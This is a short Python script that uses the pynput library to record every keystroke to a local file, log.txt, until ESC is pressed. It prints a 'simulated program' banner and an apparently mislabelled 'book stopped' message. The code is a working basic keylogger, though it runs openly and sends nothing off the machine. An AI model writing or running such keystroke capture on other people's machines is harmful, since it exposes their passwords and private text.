

from pynput.keyboard import Key, Listener

print(" Simulated program Running... (Press ESC to stop)\n")

log_file = "log.txt"

def on_press(key):
    with open(log_file, "a") as f:
        try:
            f.write(f"{key.char}")
        except AttributeError:
            f.write(f"[{key}]")

def on_release(key):
    if key == Key.esc:
        print("\n book stopped.")
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()